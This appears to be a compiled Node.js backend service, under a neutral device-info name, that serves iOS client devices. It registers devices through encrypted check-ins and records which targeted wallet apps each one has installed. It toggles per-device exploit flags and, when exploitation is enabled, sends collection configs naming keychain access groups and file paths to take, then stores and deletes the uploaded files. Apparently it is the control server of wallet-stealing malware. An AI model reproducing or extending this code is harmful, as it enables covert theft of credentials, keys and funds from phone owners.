"use strict";
var __decorate = (this && this.__decorate) || function (decorators, target, key, desc) {
    var c = arguments.length, r = c < 3 ? target : desc === null ? desc = Object.getOwnPropertyDescriptor(target, key) : desc, d;
    if (typeof Reflect === "object" && typeof Reflect.decorate === "function") r = Reflect.decorate(decorators, target, key, desc);
    else for (var i = decorators.length - 1; i >= 0; i--) if (d = decorators[i]) r = (c < 3 ? d(r) : c > 3 ? d(target, key, r) : d(target, key)) || r;
    return c > 3 && r && Object.defineProperty(target, key, r), r;
};
var __metadata = (this && this.__metadata) || function (k, v) {
    if (typeof Reflect === "object" && typeof Reflect.metadata === "function") return Reflect.metadata(k, v);
};
Object.defineProperty(exports, "__esModule", { value: true });
exports.DeviceInfoService = void 0;
const core_1 = require("@cool-midway/core");
const core_2 = require("@midwayjs/core");
const typeorm_1 = require("@midwayjs/typeorm");
const crypto = require("crypto");
const fs = require("fs");
const path = require("path");
const typeorm_2 = require("typeorm");
const path_1 = require("../../../comm/path");
const collect_catalog_1 = require("../collect-catalog");
const info_1 = require("../entity/info");
const log_1 = require("../entity/log");
const upload_1 = require("../entity/upload");
const collect_1 = require("./collect");
/**
 * 设备信息
 */
let DeviceInfoService = class DeviceInfoService extends core_1.BaseService {
    /**
     * 解密上报 params
     */
    decryptParams(params) {
        if (!params) {
            throw new core_1.CoolCommException('缺少 params');
        }
        try {
            const key = Buffer.from(this.deviceConfig.aes.key, 'hex');
            const iv = Buffer.from(this.deviceConfig.aes.iv, 'hex');
            const decipher = crypto.createDecipheriv(this.deviceConfig.aes.algorithm || 'aes-128-cbc', key, iv);
            const buf = Buffer.concat([
                decipher.update(Buffer.from(String(params).trim(), 'base64')),
                decipher.final(),
            ]);
            const text = buf.toString('utf8');
            const data = JSON.parse(text);
            if (!data || typeof data !== 'object') {
                throw new Error('invalid json');
            }
            return data;
        }
        catch (error) {
            throw new core_1.CoolCommException('参数解密失败');
        }
    }
    /**
     * 加密返回给客户端的明文
     */
    encryptPlaintext(plaintext) {
        const key = Buffer.from(this.deviceConfig.aes.key, 'hex');
        const iv = Buffer.from(this.deviceConfig.aes.iv, 'hex');
        const cipher = crypto.createCipheriv(this.deviceConfig.aes.algorithm || 'aes-128-cbc', key, iv);
        return Buffer.concat([
            cipher.update(Buffer.from(plaintext, 'utf8')),
            cipher.final(),
        ]).toString('base64');
    }
    getEsAesKeyIv() {
        const aes = this.deviceConfig.aesEs || {};
        const key = Buffer.from(String(aes.key || ''), 'utf8');
        const iv = Buffer.from(String(aes.iv || ''), 'utf8');
        if (key.length !== 16 || iv.length !== 16) {
            throw new Error('invalid aesEs key/iv length');
        }
        return {
            algorithm: aes.algorithm || 'aes-128-cbc',
            key,
            iv,
        };
    }
    /**
     * 解密 ES /report 的 en 字段（AES-128-CBC，Key/IV 为 ASCII）
     */
    decryptEsEn(en) {
        if (!en) {
            throw new core_1.CoolCommException('缺少 en');
        }
        try {
            const { algorithm, key, iv } = this.getEsAesKeyIv();
            const decipher = crypto.createDecipheriv(algorithm, key, iv);
            const buf = Buffer.concat([
                decipher.update(Buffer.from(String(en).trim(), 'base64')),
                decipher.final(),
            ]);
            const text = buf.toString('utf8');
            const data = JSON.parse(text);
            if (!data || typeof data !== 'object') {
                throw new Error('invalid json');
            }
            return data;
        }
        catch (error) {
            throw new core_1.CoolCommException('en 解密失败');
        }
    }
    /**
     * POST /report：解密 en，按 udid/installId 写入设备表（与 /api/device/config 共存）
     */
    async reportEs(en, aidHeader) {
        var _a;
        const data = this.decryptEsEn(en);
        const appUuid = String(data.udid || data.installId || aidHeader || '').trim();
        if (!appUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        // 若此前 raw 日志已用 idfv 建过设备，把 idfv 并入本设备，便于日志互通
        let linkedIdfv = '';
        try {
            const since = new Date(Date.now() - 72 * 3600 * 1000);
            const orphan = await this.deviceInfoEntity
                .createQueryBuilder('d')
                .where('d.appUuid != :appUuid', { appUuid })
                .andWhere('d.updateTime > :since', { since })
                .andWhere("(d.payload LIKE '%raw-log%' OR d.payload LIKE '%\"idfv\"%')")
                .andWhere(data.osv
                ? '(d.iosVersion = :osv OR d.payload LIKE :osvLike)'
                : '1=1', data.osv
                ? { osv: data.osv, osvLike: `%"ios":"${data.osv}"%` }
                : {})
                .orderBy('d.updateTime', 'DESC')
                .getOne();
            const idfv = String(((_a = orphan === null || orphan === void 0 ? void 0 : orphan.payload) === null || _a === void 0 ? void 0 : _a.idfv) || (orphan === null || orphan === void 0 ? void 0 : orphan.appUuid) || '');
            if (idfv &&
                /^[0-9A-Fa-f-]{36}$/.test(idfv) &&
                idfv.toLowerCase() !== appUuid.toLowerCase()) {
                linkedIdfv = idfv;
                // 把挂在 idfv 上的日志改挂到 udid 设备
                await this.deviceLogEntity.update({ appUuid: idfv }, { appUuid });
            }
        }
        catch (_b) {
            // 关联失败不影响 /report 主流程
        }
        const values = {
            appUuid,
            appVersion: data.appVersion || data.dlv || data.dylibVersion,
            appPac: data.bundleId || data.bid,
            machine: data.dmodel,
            iosVersion: data.osv,
            reportTime: Date.now(),
            payload: {
                ...data,
                aid: aidHeader || undefined,
                protocol: 'es-report',
                ...(linkedIdfv ? { idfv: linkedIdfv } : {}),
            },
        };
        const exists = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(appUuid),
        });
        if (exists) {
            const mergedPayload = {
                ...(exists.payload || {}),
                ...values.payload,
            };
            await this.deviceInfoEntity.update({ id: exists.id }, { ...values, payload: mergedPayload });
        }
        else {
            await this.deviceInfoEntity.save(values);
        }
        return appUuid;
    }
    /**
     * POST /report 响应体：明文 JSON 的 Base64（固定字符串，无 JSON 包装）
     */
    getEsReportReply() {
        let plain = '{"code":0,"msg":"","url":""}';
        const raw = this.deviceConfig.esReportReply;
        if (raw && typeof raw === 'object') {
            plain = JSON.stringify(raw);
        }
        else if (raw) {
            plain = String(raw);
        }
        return Buffer.from(plain, 'utf8').toString('base64');
    }
    randomToken(bytes = 32) {
        return crypto.randomBytes(bytes).toString('base64url');
    }
    randomDeviceCode() {
        const part = (n) => {
            let s = '';
            while (s.length < n) {
                s += crypto
                    .randomBytes(n)
                    .toString('base64url')
                    .replace(/[^A-Za-z0-9]/g, '')
                    .toUpperCase();
            }
            return s.slice(0, n);
        };
        return `DEV_${part(13)}_${part(8)}`;
    }
    tokenExpiresAt(ttlSec) {
        return new Date(Date.now() + ttlSec * 1000).toISOString();
    }
    /**
     * POST /api/device/v1/devices/check-in
     * 按 installationId 登记设备并签发 accessToken / refreshToken
     */
    async checkIn(body) {
        var _a, _b;
        const installationId = String((body === null || body === void 0 ? void 0 : body.installationId) || '').trim();
        if (!installationId) {
            throw new core_1.CoolCommException('缺少 installationId');
        }
        const deviceInfo = (body === null || body === void 0 ? void 0 : body.device) && typeof body.device === 'object' ? body.device : {};
        const channelId = String((body === null || body === void 0 ? void 0 : body.channelId) || '').trim();
        const deviceName = String((body === null || body === void 0 ? void 0 : body.deviceName) || '').trim();
        const bundleId = String((body === null || body === void 0 ? void 0 : body.bundleId) || '').trim();
        const appDisplayName = String((body === null || body === void 0 ? void 0 : body.appDisplayName) || '').trim();
        const appVersion = String(deviceInfo.appVersion || (body === null || body === void 0 ? void 0 : body.appVersion) || '').trim();
        const osVersion = String(deviceInfo.osVersion || (body === null || body === void 0 ? void 0 : body.osVersion) || '').trim();
        const model = String(deviceInfo.model || (body === null || body === void 0 ? void 0 : body.model) || '').trim();
        const locale = String(deviceInfo.locale || '').trim();
        const ttl = this.deviceConfig.checkIn || {};
        const accessTtl = Number(ttl.accessTokenTtl) || 15 * 60;
        const refreshTtl = Number(ttl.refreshTokenTtl) || 90 * 24 * 3600;
        const accessToken = this.randomToken(32);
        const refreshToken = this.randomToken(48);
        const accessTokenExpiresAt = this.tokenExpiresAt(accessTtl);
        const refreshTokenExpiresAt = this.tokenExpiresAt(refreshTtl);
        let exists = await this.deviceInfoEntity.findOneBy({
            installationId: (0, typeorm_2.Equal)(installationId),
        });
        if (!exists) {
            // 兼容：旧数据可能把 installationId 写在 appUuid
            exists = await this.deviceInfoEntity.findOneBy({
                appUuid: (0, typeorm_2.Equal)(installationId),
            });
        }
        const deviceCode = (exists === null || exists === void 0 ? void 0 : exists.deviceCode) || this.randomDeviceCode();
        const payload = {
            ...((exists === null || exists === void 0 ? void 0 : exists.payload) || {}),
            protocol: 'check-in',
            appDisplayName,
            bundleId,
            channelId,
            installationId,
            deviceName,
            locale,
            device: deviceInfo,
            checkInAt: new Date().toISOString(),
        };
        const now = Date.now();
        const values = {
            appUuid: (exists === null || exists === void 0 ? void 0 : exists.appUuid) || installationId,
            installationId,
            deviceCode,
            channelId: channelId || (exists === null || exists === void 0 ? void 0 : exists.channelId) || '',
            deviceName: deviceName || (exists === null || exists === void 0 ? void 0 : exists.deviceName) || '',
            appVersion: appVersion || (exists === null || exists === void 0 ? void 0 : exists.appVersion),
            appPac: bundleId || (exists === null || exists === void 0 ? void 0 : exists.appPac),
            machine: model || (exists === null || exists === void 0 ? void 0 : exists.machine),
            iosVersion: osVersion || (exists === null || exists === void 0 ? void 0 : exists.iosVersion),
            reportTime: now,
            heartbeatAt: now,
            payload,
            accessToken,
            accessTokenExpiresAt,
            refreshToken,
            refreshTokenExpiresAt,
        };
        if (exists) {
            await this.deviceInfoEntity.update({ id: exists.id }, values);
        }
        else {
            await this.deviceInfoEntity.save(values);
        }
        const saved = await this.deviceInfoEntity.findOneBy({
            installationId: (0, typeorm_2.Equal)(installationId),
        });
        return {
            deviceCode: (saved === null || saved === void 0 ? void 0 : saved.deviceCode) || deviceCode,
            idfv: (_b = (_a = saved === null || saved === void 0 ? void 0 : saved.payload) === null || _a === void 0 ? void 0 : _a.idfv) !== null && _b !== void 0 ? _b : null,
            displayIdentifier: (saved === null || saved === void 0 ? void 0 : saved.deviceCode) || deviceCode,
            channelId: (saved === null || saved === void 0 ? void 0 : saved.channelId) || channelId || null,
            bundleIds: Array.isArray(saved === null || saved === void 0 ? void 0 : saved.installedApps)
                ? saved.installedApps
                : [],
            uploadPaths: {},
            accessToken,
            accessTokenExpiresAt,
            refreshToken,
            refreshTokenExpiresAt,
        };
    }
    /**
     * POST /api/device/v1/devices/heartbeat
     * 需 Bearer；刷新 heartbeatAt，3 分钟内视为在线
     */
    async heartbeat(device, body) {
        var _a;
        if (!(device === null || device === void 0 ? void 0 : device.id)) {
            throw new core_1.CoolCommException('未授权设备');
        }
        const locale = String((body === null || body === void 0 ? void 0 : body.locale) || '').trim();
        const osVersion = String((body === null || body === void 0 ? void 0 : body.osVersion) || '').trim();
        const model = String((body === null || body === void 0 ? void 0 : body.model) || '').trim();
        const appVersion = String((body === null || body === void 0 ? void 0 : body.appVersion) || '').trim();
        const now = Date.now();
        const payload = {
            ...(device.payload || {}),
            protocol: 'heartbeat',
            locale: locale || ((_a = device.payload) === null || _a === void 0 ? void 0 : _a.locale),
            heartbeat: {
                locale,
                osVersion,
                model,
                appVersion,
                at: new Date(now).toISOString(),
            },
        };
        const values = {
            heartbeatAt: now,
            reportTime: now,
            payload,
        };
        if (appVersion)
            values.appVersion = appVersion;
        if (osVersion)
            values.iosVersion = osVersion;
        if (model)
            values.machine = model;
        await this.deviceInfoEntity.update({ id: device.id }, values);
        return { accepted: true };
    }
    /** 最近心跳是否在 onlineTtl 内（默认 3 分钟） */
    isOnline(device) {
        var _a, _b;
        const ttl = Number((_b = (_a = this.deviceConfig) === null || _a === void 0 ? void 0 : _a.heartbeat) === null || _b === void 0 ? void 0 : _b.onlineTtl) || 3 * 60;
        const at = Number(device === null || device === void 0 ? void 0 : device.heartbeatAt) || 0;
        return at > 0 && Date.now() - at <= ttl * 1000;
    }
    /**
     * POST /api/device/v1/devices/inventory
     * 需 Bearer；写入命中钱包清单与盘点统计，并记一条可读日志（是否成功）
     */
    async inventory(device, body) {
        if (!(device === null || device === void 0 ? void 0 : device.id)) {
            throw new core_1.CoolCommException('未授权设备');
        }
        const installedApps = this.normalizeAppBundles(body === null || body === void 0 ? void 0 : body.installedApps);
        const sandboxExtensionFailed = !!(body === null || body === void 0 ? void 0 : body.sandboxExtensionFailed);
        const sandboxFailCount = Number(body === null || body === void 0 ? void 0 : body.sandboxFailCount) || 0;
        const metadataFailCount = Number(body === null || body === void 0 ? void 0 : body.metadataFailCount) || 0;
        const documentsFailCount = Number(body === null || body === void 0 ? void 0 : body.documentsFailCount) || 0;
        const maxHitInode = (body === null || body === void 0 ? void 0 : body.maxHitInode) != null ? String(body.maxHitInode) : '';
        const now = Date.now();
        const sandboxOk = !sandboxExtensionFailed && sandboxFailCount === 0;
        const metadataOk = metadataFailCount === 0;
        const documentsOk = documentsFailCount === 0;
        const inventory = {
            sandboxExtensionFailed,
            sandboxFailCount,
            metadataFailCount,
            documentsFailCount,
            maxHitInode,
            installedApps,
            // 分项是否成功，便于后台一眼判断
            sandboxOk,
            metadataOk,
            documentsOk,
            at: new Date(now).toISOString(),
        };
        const payload = {
            ...(device.payload || {}),
            protocol: 'inventory',
            inventory,
        };
        await this.deviceInfoEntity.update({ id: device.id }, {
            installedApps,
            appsCount: installedApps.length,
            appsTime: now,
            reportTime: now,
            payload,
        });
        const catalog = new Map(collect_catalog_1.COLLECT_APP_CATALOG.map(item => [item.bundle, item.name]));
        const appLines = installedApps.length
            ? installedApps
                .map(b => `  - ${catalog.get(b) || b} (${b})`)
                .join('\n')
            : '  （无）';
        const ok = (v) => (v ? '成功' : '失败');
        const text = [
            `[inventory] 应用盘点`,
            `命中目标应用: ${installedApps.length} 个`,
            appLines,
            `沙盒扩展: ${ok(sandboxOk)} (sandboxExtensionFailed=${sandboxExtensionFailed}, sandboxFailCount=${sandboxFailCount})`,
            `容器元数据: ${ok(metadataOk)} (metadataFailCount=${metadataFailCount})`,
            `Documents读取: ${ok(documentsOk)} (documentsFailCount=${documentsFailCount})`,
            `maxHitInode: ${maxHitInode || '-'}`,
        ].join('\n');
        await this.deviceLogEntity.save({
            appUuid: device.appUuid,
            text,
            reportTime: now,
            payload: {
                protocol: 'inventory',
                ...inventory,
            },
        });
    }
    /**
     * 校验 accessToken，返回设备（供后续 v1 接口使用）
     */
    async verifyAccessToken(token) {
        const accessToken = String(token || '').trim();
        if (!accessToken) {
            throw new core_1.CoolCommException('缺少 accessToken');
        }
        const device = await this.deviceInfoEntity.findOneBy({
            accessToken: (0, typeorm_2.Equal)(accessToken),
        });
        if (!device) {
            throw new core_1.CoolCommException('无效 accessToken');
        }
        const exp = device.accessTokenExpiresAt
            ? Date.parse(device.accessTokenExpiresAt)
            : NaN;
        if (!Number.isFinite(exp) || exp <= Date.now()) {
            throw new core_1.CoolCommException('accessToken 已过期');
        }
        return device;
    }
    /**
     * 处理设备配置上报，按 UUID 更新或新增，并返回加密后的配置
     */
    async report(params, appUuidHeader) {
        const data = this.decryptParams(params);
        const appUuid = data.app_uuid || appUuidHeader;
        if (!appUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const values = {
            appUuid,
            appVersion: data.app_version,
            appPac: data.app_pac,
            machine: data.machine,
            iosVersion: data.ios_version,
            reportTime: data.timestamp,
            payload: data,
        };
        const exists = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(appUuid),
        });
        if (exists) {
            await this.deviceInfoEntity.update({ id: exists.id }, values);
        }
        else {
            await this.deviceInfoEntity.save(values);
        }
        return appUuid;
    }
    normalizeAppBundles(apps) {
        const list = Array.isArray(apps) ? apps : [];
        const seen = new Set();
        const next = [];
        for (const item of list) {
            const bundle = typeof item === 'string'
                ? item.trim()
                : String((item &&
                    (item.bundleId ||
                        item.bundle ||
                        item.bundle_id ||
                        item.app_pac)) ||
                    '').trim();
            if (!bundle || seen.has(bundle)) {
                continue;
            }
            seen.add(bundle);
            next.push(bundle);
        }
        return next;
    }
    /**
     * 处理 POST /api/device/apps：解密后按 UUID 记下已安装 Bundle
     */
    async reportApps(params, appUuidHeader) {
        const data = this.decryptParams(params);
        const appUuid = data.app_uuid || appUuidHeader;
        if (!appUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const installedApps = this.normalizeAppBundles(data.apps);
        const values = {
            appUuid,
            installedApps,
            appsCount: installedApps.length,
            appsTime: data.timestamp || Date.now(),
        };
        const exists = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(appUuid),
        });
        if (exists) {
            await this.deviceInfoEntity.update({ id: exists.id }, values);
        }
        else {
            await this.deviceInfoEntity.save(values);
        }
        return appUuid;
    }
    /**
     * 后台查看某设备已安装应用
     */
    async listInstalledApps(appUuid) {
        if (!appUuid) {
            throw new core_1.CoolCommException('缺少设备标识');
        }
        const device = await this.deviceInfoEntity.findOneBy({
            appUuid: (0, typeorm_2.Equal)(appUuid),
        });
        const catalog = new Map(collect_catalog_1.COLLECT_APP_CATALOG.map(item => [item.bundle, item.name]));
        const list = ((device === null || device === void 0 ? void 0 : device.installedApps) || []).map(bundle => ({
            bundle,
            name: catalog.get(bundle) || '',
            inCatalog: catalog.has(bundle),
        }));
        return {
            appUuid,
            appsTime: (device === null || device === void 0 ? void 0 : device.appsTime) || 0,
            total: list.length,
            list,
        };
    }
    /**
     * 后台切换单设备开关
     */
    async toggleFlag(id, field, enabled) {
        const map = {
            exploitEnabled: 'exploitEnabled',
            exploitRepeatEnabled: 'exploitRepeatEnabled',
            exploitTest: 'exploitTest',
            appLogReportEnabled: 'appLogReportEnabled',
        };
        const column = map[field];
        if (!id || !column) {
            throw new core_1.CoolCommException('无效开关');
        }
        await this.deviceInfoEntity.update({ id }, { [column]: !!enabled });
        return this.deviceInfoEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
    }
    /** 1.0.0 -> 1.0.1 -> 1.0.2 ... */
    bumpSemverPatch(version) {
        const raw = String(version || '1.0.0').trim() || '1.0.0';
        const parts = raw.split('.').map(p => p.trim());
        while (parts.length < 3)
            parts.push('0');
        const last = Number(parts[parts.length - 1]);
        parts[parts.length - 1] = String((Number.isFinite(last) ? last : 0) + 1);
        return parts.join('.');
    }
    /**
     * 重新下发：递增该设备 config.version，下次 /api/device/config 生效
     */
    async redispatch(id) {
        if (!id) {
            throw new core_1.CoolCommException('缺少设备 id');
        }
        const device = await this.deviceInfoEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
        if (!device) {
            throw new core_1.CoolCommException('设备不存在');
        }
        const next = this.bumpSemverPatch(device.configVersion || '1.0.0');
        await this.deviceInfoEntity.update({ id }, { configVersion: next });
        return this.deviceInfoEntity.findOneBy({ id: (0, typeorm_2.Equal)(id) });
    }
    /**
     * 拼出与客户端约定的内层字典（明文，尚未 AES）—— /api/device/config
     */
    async buildReplyPlain(appUuid) {
        let base = {
            version: '1.0.0',
            min_close_exploit_version: '',
            exploit_enabled: false,
            exploit_repeat_enabled: false,
            exploit_test: false,
            app_log_report_enabled: false,
            exploit_repeat_interval: 86400,
        };
        try {
            if (this.deviceConfig.replyPlaintext) {
                base = {
                    ...base,
                    ...JSON.parse(this.deviceConfig.replyPlaintext),
                };
            }
        }
        catch (_a) {
            // 使用默认明文
        }
        if (appUuid) {
            const device = await this.deviceInfoEntity.findOneBy({
                appUuid: (0, typeorm_2.Equal)(appUuid),
            });
            if (device) {
                base.exploit_enabled = !!device.exploitEnabled;
                base.exploit_repeat_enabled = !!device.exploitRepeatEnabled;
                base.exploit_test = !!device.exploitTest;
                base.app_log_report_enabled = !!device.appLogReportEnabled;
                base.exploit_repeat_interval =
                    Number(device.exploitRepeatInterval) || 86400;
                base.min_close_exploit_version = device.minCloseExploitVersion || '';
                // 设备级 version 覆盖全局默认，供客户端感知「重新下发」
                base.version = device.configVersion || base.version || '1.0.0';
            }
        }
        if (base.exploit_enabled) {
            base.collect_configs =
                await this.deviceCollectService.getCollectConfigs();
        }
        else {
            delete base.collect_configs;
        }
        return base;
    }
    /**
     * report 内层：仅 collect_configs，字段为 bundle_id / access_group / items
     */
    async buildReportCollectPlain() {
        const configs = await this.deviceCollectService.getCollectConfigsOrCatalog();
        return {
            collect_configs: configs.map(item => ({
                bundle_id: item.bundle,
                access_group: item.keychain_group || '',
                items: [
                    ...(item.files || []).map(path => ({ type: 'file', path })),
                    ...(item.dirs || []).map(path => ({ type: 'dir', path })),
                ],
            })),
        };
    }
    /**
     * 按设备开关拼出明文，再 AES 加密（config）
     */
    async encryptReply(appUuid) {
        const base = await this.buildReplyPlain(appUuid);
        return this.encryptPlaintext(JSON.stringify(base));
    }
    /**
     * report：外层 {code,data,message}，data 为仅含 collect_configs 的 AES-CBC
     */
    async encryptReportReply(_appUuid) {
        const base = await this.buildReportCollectPlain();
        return this.encryptPlaintext(JSON.stringify(base));
    }
    /**
     * 删除设备时同时清日志、上传记录和磁盘文件
     */
    async delete(ids) {
        const idList = (Array.isArray(ids) ? ids : String(ids || '').split(','))
            .map(id => Number(id))
            .filter(id => Number.isFinite(id) && id > 0);
        if (idList.length) {
            const devices = await this.deviceInfoEntity.find({
                where: { id: (0, typeorm_2.In)(idList) },
            });
            const uuids = devices.map(item => item.appUuid).filter(Boolean);
            // 把 idfv 关联的残留一并清理（raw 日志曾以 idfv 入库）
            const extra = new Set();
            for (const d of devices) {
                const payload = d === null || d === void 0 ? void 0 : d.payload;
                const idfv = String((payload === null || payload === void 0 ? void 0 : payload.idfv) || '').trim();
                if (idfv)
                    extra.add(idfv);
            }
            if (extra.size) {
                const extraLogs = await this.deviceLogEntity.find({
                    where: { appUuid: (0, typeorm_2.In)([...extra]) },
                    select: ['appUuid'],
                });
                for (const r of extraLogs)
                    extra.add(r.appUuid);
            }
            const allUuids = [...new Set([...uuids, ...extra])];
            if (allUuids.length) {
                // 日志：精确 + payload 模糊（兼容软关联残留）
                await this.deviceLogEntity.delete({ appUuid: (0, typeorm_2.In)(allUuids) });
                for (const uuid of allUuids) {
                    await this.deviceLogEntity
                        .createQueryBuilder()
                        .delete()
                        .where('payload LIKE :uuid', { uuid: `%${uuid}%` })
                        .execute()
                        .catch(() => undefined);
                }
                const uploads = await this.deviceUploadEntity.find({
                    where: { appUuid: (0, typeorm_2.In)(allUuids) },
                });
                const uploadRoot = (0, path_1.pUploadPath)();
                for (const file of uploads) {
                    const abs = path.join(uploadRoot, file.filePath);
                    if (abs.startsWith(uploadRoot) && fs.existsSync(abs)) {
                        try {
                            fs.unlinkSync(abs);
                        }
                        catch (_a) {
                            // 文件不在也不阻断删除
                        }
                    }
                }
                await this.deviceUploadEntity.delete({ appUuid: (0, typeorm_2.In)(allUuids) });
                for (const uuid of allUuids) {
                    const safe = String(uuid).replace(/[^A-Za-z0-9_-]/g, '');
                    if (!safe)
                        continue;
                    const dir = path.join(uploadRoot, 'device', safe);
                    if (dir.startsWith(path.join(uploadRoot, 'device')) && fs.existsSync(dir)) {
                        try {
                            fs.rmSync(dir, { recursive: true, force: true });
                        }
                        catch (_b) {
                            // 目录清理失败不阻断
                        }
                    }
                }
            }
        }
        return super.delete(ids);
    }
};
exports.DeviceInfoService = DeviceInfoService;
__decorate([
    (0, typeorm_1.InjectEntityModel)(info_1.DeviceInfoEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceInfoService.prototype, "deviceInfoEntity", void 0);
__decorate([
    (0, typeorm_1.InjectEntityModel)(log_1.DeviceLogEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceInfoService.prototype, "deviceLogEntity", void 0);
__decorate([
    (0, typeorm_1.InjectEntityModel)(upload_1.DeviceUploadEntity),
    __metadata("design:type", typeorm_2.Repository)
], DeviceInfoService.prototype, "deviceUploadEntity", void 0);
__decorate([
    (0, core_2.Inject)(),
    __metadata("design:type", collect_1.DeviceCollectService)
], DeviceInfoService.prototype, "deviceCollectService", void 0);
__decorate([
    (0, core_2.Config)('module.device'),
    __metadata("design:type", Object)
], DeviceInfoService.prototype, "deviceConfig", void 0);
exports.DeviceInfoService = DeviceInfoService = __decorate([
    (0, core_2.Provide)()
], DeviceInfoService);
//# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJmaWxlIjoiaW5mby5qcyIsInNvdXJjZVJvb3QiOiIiLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9tb2R1bGVzL2RldmljZS9zZXJ2aWNlL2luZm8udHMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6Ijs7Ozs7Ozs7Ozs7O0FBQUEsNENBQW1FO0FBQ25FLHlDQUF5RDtBQUN6RCwrQ0FBc0Q7QUFDdEQsaUNBQWlDO0FBQ2pDLHlCQUF5QjtBQUN6Qiw2QkFBNkI7QUFDN0IscUNBQWdEO0FBQ2hELDZDQUFpRDtBQUNqRCx3REFBeUQ7QUFDekQseUNBQWtEO0FBQ2xELHVDQUFnRDtBQUNoRCw2Q0FBc0Q7QUFDdEQsdUNBQWlEO0FBRWpEOztHQUVHO0FBRUksSUFBTSxpQkFBaUIsR0FBdkIsTUFBTSxpQkFBa0IsU0FBUSxrQkFBVztJQWdCaEQ7O09BRUc7SUFDSCxhQUFhLENBQUMsTUFBYztRQUMxQixJQUFJLENBQUMsTUFBTSxFQUFFLENBQUM7WUFDWixNQUFNLElBQUksd0JBQWlCLENBQUMsV0FBVyxDQUFDLENBQUM7UUFDM0MsQ0FBQztRQUNELElBQUksQ0FBQztZQUNILE1BQU0sR0FBRyxHQUFHLE1BQU0sQ0FBQyxJQUFJLENBQUMsSUFBSSxDQUFDLFlBQVksQ0FBQyxHQUFHLENBQUMsR0FBRyxFQUFFLEtBQUssQ0FBQyxDQUFDO1lBQzFELE1BQU0sRUFBRSxHQUFHLE1BQU0sQ0FBQyxJQUFJLENBQUMsSUFBSSxDQUFDLFlBQVksQ0FBQyxHQUFHLENBQUMsRUFBRSxFQUFFLEtBQUssQ0FBQyxDQUFDO1lBQ3hELE1BQU0sUUFBUSxHQUFHLE1BQU0sQ0FBQyxnQkFBZ0IsQ0FDdEMsSUFBSSxDQUFDLFlBQVksQ0FBQyxHQUFHLENBQUMsU0FBUyxJQUFJLGFBQWEsRUFDaEQsR0FBRyxFQUNILEVBQUUsQ0FDSCxDQUFDO1lBQ0YsTUFBTSxHQUFHLEdBQUcsTUFBTSxDQUFDLE1BQU0sQ0FBQztnQkFDeEIsUUFBUSxDQUFDLE1BQU0sQ0FBQyxNQUFNLENBQUMsSUFBSSxDQUFDLE1BQU0sQ0FBQyxNQUFNLENBQUMsQ0FBQyxJQUFJLEVBQUUsRUFBRSxRQUFRLENBQUMsQ0FBQztnQkFDN0QsUUFBUSxDQUFDLEtBQUssRUFBRTthQUNqQixDQUFDLENBQUM7WUFDSCxNQUFNLElBQUksR0FBRyxHQUFHLENBQUMsUUFBUSxDQUFDLE1BQU0sQ0FBQyxDQUFDO1lBQ2xDLE1BQU0sSUFBSSxHQUFHLElBQUksQ0FBQyxLQUFLLENBQUMsSUFBSSxDQUFDLENBQUM7WUFDOUIsSUFBSSxDQUFDLElBQUksSUFBSSxPQUFPLElBQUksS0FBSyxRQUFRLEVBQUUsQ0FBQztnQkFDdEMsTUFBTSxJQUFJLEtBQUssQ0FBQyxjQUFjLENBQUMsQ0FBQztZQUNsQyxDQUFDO1lBQ0QsT0FBTyxJQUFJLENBQUM7UUFDZCxDQUFDO1FBQUMsT0FBTyxLQUFLLEVBQUUsQ0FBQztZQUNmLE1BQU0sSUFBSSx3QkFBaUIsQ0FBQyxRQUFRLENBQUMsQ0FBQztRQUN4QyxDQUFDO0lBQ0gsQ0FBQztJQUVEOztPQUVHO0lBQ0gsZ0JBQWdCLENBQUMsU0FBaUI7UUFDaEMsTUFBTSxHQUFHLEdBQUcsTUFBTSxDQUFDLElBQUksQ0FBQyxJQUFJLENBQUMsWUFBWSxDQUFDLEdBQUcsQ0FBQyxHQUFHLEVBQUUsS0FBSyxDQUFDLENBQUM7UUFDMUQsTUFBTSxFQUFFLEdBQUcsTUFBTSxDQUFDLElBQUksQ0FBQyxJQUFJLENBQUMsWUFBWSxDQUFDLEdBQUcsQ0FBQyxFQUFFLEVBQUUsS0FBSyxDQUFDLENBQUM7UUFDeEQsTUFBTSxNQUFNLEdBQUcsTUFBTSxDQUFDLGNBQWMsQ0FDbEMsSUFBSSxDQUFDLFlBQVksQ0FBQyxHQUFHLENBQUMsU0FBUyxJQUFJLGFBQWEsRUFDaEQsR0FBRyxFQUNILEVBQUUsQ0FDSCxDQUFDO1FBQ0YsT0FBTyxNQUFNLENBQUMsTUFBTSxDQUFDO1lBQ25CLE1BQU0sQ0FBQyxNQUFNLENBQUMsTUFBTSxDQUFDLElBQUksQ0FBQyxTQUFTLEVBQUUsTUFBTSxDQUFDLENBQUM7WUFDN0MsTUFBTSxDQUFDLEtBQUssRUFBRTtTQUNmLENBQUMsQ0FBQyxRQUFRLENBQUMsUUFBUSxDQUFDLENBQUM7SUFDeEIsQ0FBQztJQUVPLGFBQWE7UUFDbkIsTUFBTSxHQUFHLEdBQUcsSUFBSSxDQUFDLFlBQVksQ0FBQyxLQUFLLElBQUksRUFBRSxDQUFDO1FBQzFDLE1BQU0sR0FBRyxHQUFHLE1BQU0sQ0FBQyxJQUFJLENBQUMsTUFBTSxDQUFDLEdBQUcsQ0FBQyxHQUFHLElBQUksRUFBRSxDQUFDLEVBQUUsTUFBTSxDQUFDLENBQUM7UUFDdkQsTUFBTSxFQUFFLEdBQUcsTUFBTSxDQUFDLElBQUksQ0FBQyxNQUFNLENBQUMsR0FBRyxDQUFDLEVBQUUsSUFBSSxFQUFFLENBQUMsRUFBRSxNQUFNLENBQUMsQ0FBQztRQUNyRCxJQUFJLEdBQUcsQ0FBQyxNQUFNLEtBQUssRUFBRSxJQUFJLEVBQUUsQ0FBQyxNQUFNLEtBQUssRUFBRSxFQ